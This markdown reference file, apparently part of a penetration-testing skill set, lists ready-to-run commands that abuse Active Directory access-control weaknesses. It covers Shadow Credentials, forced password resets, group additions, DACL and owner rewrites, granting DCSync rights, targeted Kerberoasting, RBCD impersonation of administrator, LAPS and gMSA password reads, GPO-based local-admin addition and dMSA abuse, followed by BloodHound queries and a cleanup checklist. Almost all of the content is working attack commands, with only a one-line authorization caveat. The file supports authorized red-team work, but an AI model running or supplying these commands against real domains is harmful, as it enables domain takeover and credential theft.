# AD ACL / DACL Abuse Command Arsenal — `godmode-ad-acl-abuse`

Every common BloodHound control edge → the exact command that abuses it, on Windows and Linux, with the cleanup. Authorized engagements only; these **change the directory** — read before you write, change the minimum, and restore everything. `SKILL.md` carries the decision table and methodology; this file is the exhaustive tooling.

Replace `domain.local`, `DC_IP`, `attacker`, `pass`, `victim`, `TARGET$` as needed.

---

## 0. Read before you write (capture for restore)

```bash
# Current DACL of the target (save it — you restore to this)
dacledit.py -action read -target-dn 'CN=victim,CN=Users,DC=domain,DC=local' 'domain.local/attacker:pass' -dc-ip DC_IP
# Current owner
owneredit.py -action read -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# bloodyAD: read object + security descriptor
bloodyAD -u attacker -p pass -d domain.local --host DC_IP get object victim --attr nTSecurityDescriptor,userAccountControl,servicePrincipalName
```

```powershell
# PowerView: current ACEs and owner
Get-DomainObjectAcl -Identity victim -ResolveGUIDs | ?{$_.SecurityIdentifier -match 'attacker-SID'}
Get-DomainObject victim | select ntsecuritydescriptor
```

---

## 1. Extended-right / ACE GUID reference

| Right | GUID / name |
|---|---|
| DS-Replication-Get-Changes | `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` |
| DS-Replication-Get-Changes-All | `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` |
| User-Force-Change-Password | `00299570-246d-11d0-a768-00aa006e0529` |
| msDS-KeyCredentialLink (attr) | `5b47d60f-6090-40b2-9f37-2a4de88f3063` |
| Write-SPN (servicePrincipalName) | attr write |
| AllowedToAct (RBCD attr) | `msDS-AllowedToActOnBehalfOfOtherIdentity` |

---

## 2. Shadow Credentials (msDS-KeyCredentialLink) — the modern default

```bash
# Certipy — add key -> PKINIT -> recover NT hash -> remove key, in ONE command (fastest)
certipy shadow auto -u attacker@domain.local -p pass -account victim -dc-ip DC_IP
# Manual pyWhisker (cross-platform)
pywhisker -d domain.local -u attacker -p pass --target victim --action add --filename shadow
gettgtpkinit.py -cert-pfx shadow.pfx -pfx-pass '<pw>' domain.local/victim victim.ccache
export KRB5CCNAME=victim.ccache
getnthash.py -key <AS-REP-key-from-gettgtpkinit> domain.local/victim
# Cleanup (list then remove your device)
pywhisker -d domain.local -u attacker -p pass --target victim --action list
pywhisker -d domain.local -u attacker -p pass --target victim --action remove --device-id <guid>
```

```powershell
# Whisker (Windows): add key + get a Rubeus command; run it; then remove
Whisker.exe add /target:victim$
Rubeus.exe asktgt /user:victim$ /certificate:<b64> /password:<pfxpw> /getcredentials /nowrap
Whisker.exe remove /target:victim$ /deviceid:<guid>
```

Prereq: PKINIT (a DC KDC cert / AD CS). If absent, fall back to roasting or reset.

---

## 3. ForceChangePassword (reset a user's password — loud, prefer alternatives)

```bash
net rpc password victim 'NewP@ssw0rd!' -U 'domain.local/attacker%pass' -S DC_IP
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set password victim 'NewP@ssw0rd!'
# Kerberos/PtH variants
rpcclient -U 'attacker%pass' DC_IP -c 'setuserinfo2 victim 23 NewP@ssw0rd!'
```

```powershell
$cred = ConvertTo-SecureString 'NewP@ssw0rd!' -AsPlainText -Force
Set-DomainUserPassword -Identity victim -AccountPassword $cred
```

Locks the real user out of their password — record it, coordinate restore. Prefer Shadow Creds / roast.

---

## 4. AddMember / WriteProperty(member) — join a group

```bash
net rpc group addmem "Target Group" attacker -U 'domain.local/attacker%pass' -S DC_IP
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add groupMember "Target Group" attacker
# Cleanup
net rpc group delmem "Target Group" attacker -U 'domain.local/attacker%pass' -S DC_IP
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove groupMember "Target Group" attacker
```

```powershell
Add-DomainGroupMember -Identity 'Target Group' -Members attacker
Remove-DomainGroupMember -Identity 'Target Group' -Members attacker
```

---

## 5. WriteDACL → grant yourself control

```bash
# Impacket dacledit: give attacker FullControl/GenericAll over the target, then remove after
dacledit.py -action write -rights FullControl -principal attacker -target-dn 'CN=victim,...' 'domain.local/attacker:pass' -dc-ip DC_IP
dacledit.py -action remove -rights FullControl -principal attacker -target-dn 'CN=victim,...' 'domain.local/attacker:pass' -dc-ip DC_IP
# bloodyAD
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add genericAll 'CN=victim,...' attacker
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove genericAll 'CN=victim,...' attacker
# WriteDACL at domain root -> grant yourself DCSync (see godmode-dcsync-dcshadow)
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' 'domain.local/attacker:pass' -dc-ip DC_IP
```

---

## 6. WriteOwner / Owns → take ownership → WriteDACL

```bash
owneredit.py -action write -new-owner attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
dacledit.py  -action write -rights FullControl -principal attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# Restore original owner afterward
owneredit.py -action write -new-owner '<original-owner>' -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# bloodyAD
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set owner victim attacker
```

---

## 7. Chain a user-write edge into Kerberos roasting (recover the REAL password)

```powershell
# Targeted Kerberoast (GenericWrite/GenericAll): write SPN -> roast -> clear SPN
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/x'}
Rubeus.exe kerberoast /user:victim /nowrap /format:hashcat
Set-DomainObject -Identity victim -Clear serviceprincipalname
# Targeted AS-REP (write UAC): flip DONT_REQ_PREAUTH -> roast -> restore
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
Rubeus.exe asreproast /user:victim /format:hashcat /nowrap
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
```

```bash
# Impacket: iterate every writable account and targeted-Kerberoast each
targetedKerberoast.py -v -d domain.local -u attacker -p pass
```

---

## 8. Computer-object edges → RBCD / Shadow Creds / LAPS

```bash
# RBCD from GenericWrite on a computer (full chain in godmode-delegation-abuse)
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss123' -dc-ip DC_IP domain.local/attacker:pass
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write -dc-ip DC_IP domain.local/attacker:pass
getST.py -spn 'cifs/target.domain.local' -impersonate administrator -dc-ip DC_IP 'domain.local/EVIL$:P@ss123'
# cleanup
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action flush -dc-ip DC_IP domain.local/attacker:pass
addcomputer.py -computer-name 'EVIL$' -delete -dc-ip DC_IP domain.local/attacker:pass
# Read legacy LAPS password via AllExtendedRights/GenericAll on a computer
# (Windows LAPS stores msLAPS-Password / msLAPS-EncryptedPassword instead; the encrypted one
#  also needs the principal to be an authorized decryptor)
nxc ldap DC_IP -u attacker -p pass --laps
bloodyAD -u attacker -p pass -d domain.local --host DC_IP get object 'TARGET$' --attr ms-Mcs-AdmPwd
# gMSA managed password: needs the ReadGMSAPassword edge, i.e. your principal (or a group it is in)
# is listed in the gMSA's msDS-GroupMSAMembership. AllExtendedRights alone does not grant this.
# If you only hold GenericAll/WriteDACL on the gMSA, you must first add yourself to
# msDS-GroupMSAMembership (a change to restore afterwards).
nxc ldap DC_IP -u attacker -p pass --gmsa
```

---

## 9. GPO & OU abuse (one-to-many)

```bash
# pyGPOAbuse (Linux): add an immediate scheduled task via an editable GPO
pygpoabuse.py domain.local/attacker:pass -gpo-id '<GPO-GUID>' -command 'net localgroup administrators attacker /add' -dc-ip DC_IP
```

```powershell
# SharpGPOAbuse (Windows): add local admin / task via an editable GPO
SharpGPOAbuse.exe --AddComputerTask --TaskName "u" --Author x --Command cmd.exe \
  --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vuln GPO"
# OU GenericAll/WriteDACL: set an inheriting ACE, or createChild a computer and use it (RBCD)
```

Clean up the GPO task/ACE afterward — GPO abuse is high blast radius.

---

## 10. BadSuccessor / dMSA (Windows Server 2025, CVE-2025-53779)

```bash
# With CreateChild/write over an OU (pre-patch, or residual scenarios): create a dMSA linked to a target.
# Tooling: bloodyAD / SharpSuccessor / Set-ADServiceAccount. Verify patch state first.
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dmsa 'EVILDMSA' 'OU=Workstations,DC=domain,DC=local'
# Link the dMSA to a privileged predecessor so it inherits keys (msDS-ManagedAccountPrecededByLink)
# then request the dMSA's keys via the KERB-DMSA-KEY-PACKAGE on authentication.
# Full chain + current patched behavior in godmode-delegation-abuse.
```

---

## 11. BloodHound Cypher — find the edges (defensive + offensive)

```cypher
// Outbound control edges from Owned nodes
MATCH (o {owned:true})-[r:GenericAll|GenericWrite|WriteDacl|WriteOwner|AddMember|ForceChangePassword|AddKeyCredentialLink|AllExtendedRights]->(t) RETURN o.name, type(r), t.name
// Shortest path from any Owned node to Domain Admins
MATCH (o {owned:true}),(g:Group) WHERE g.name STARTS WITH 'DOMAIN ADMINS'
MATCH p=shortestPath((o)-[*1..]->(g)) RETURN p LIMIT 5
// Who can write msDS-KeyCredentialLink (Shadow Creds) on high-value targets
MATCH (n)-[:AddKeyCredentialLink]->(t {highvalue:true}) RETURN n.name, t.name
```

---

## 12. Cleanup checklist (run after every abuse)

- Remove added **ACEs** (`dacledit -action remove`) and restore the saved DACL.
- Restore the original **owner** (`owneredit`).
- Remove yourself from any **group** (`delmem`).
- Remove added **key credentials** (pyWhisker/Whisker remove by device-id).
- Clear temporary **SPNs** and restore **UAC** flips.
- Flush **RBCD** attributes and delete created **machine accounts**.
- Remove GPO **tasks/ACEs**; delete created **dMSA** objects.
- Revoke any **DCSync** rights granted at the domain root.
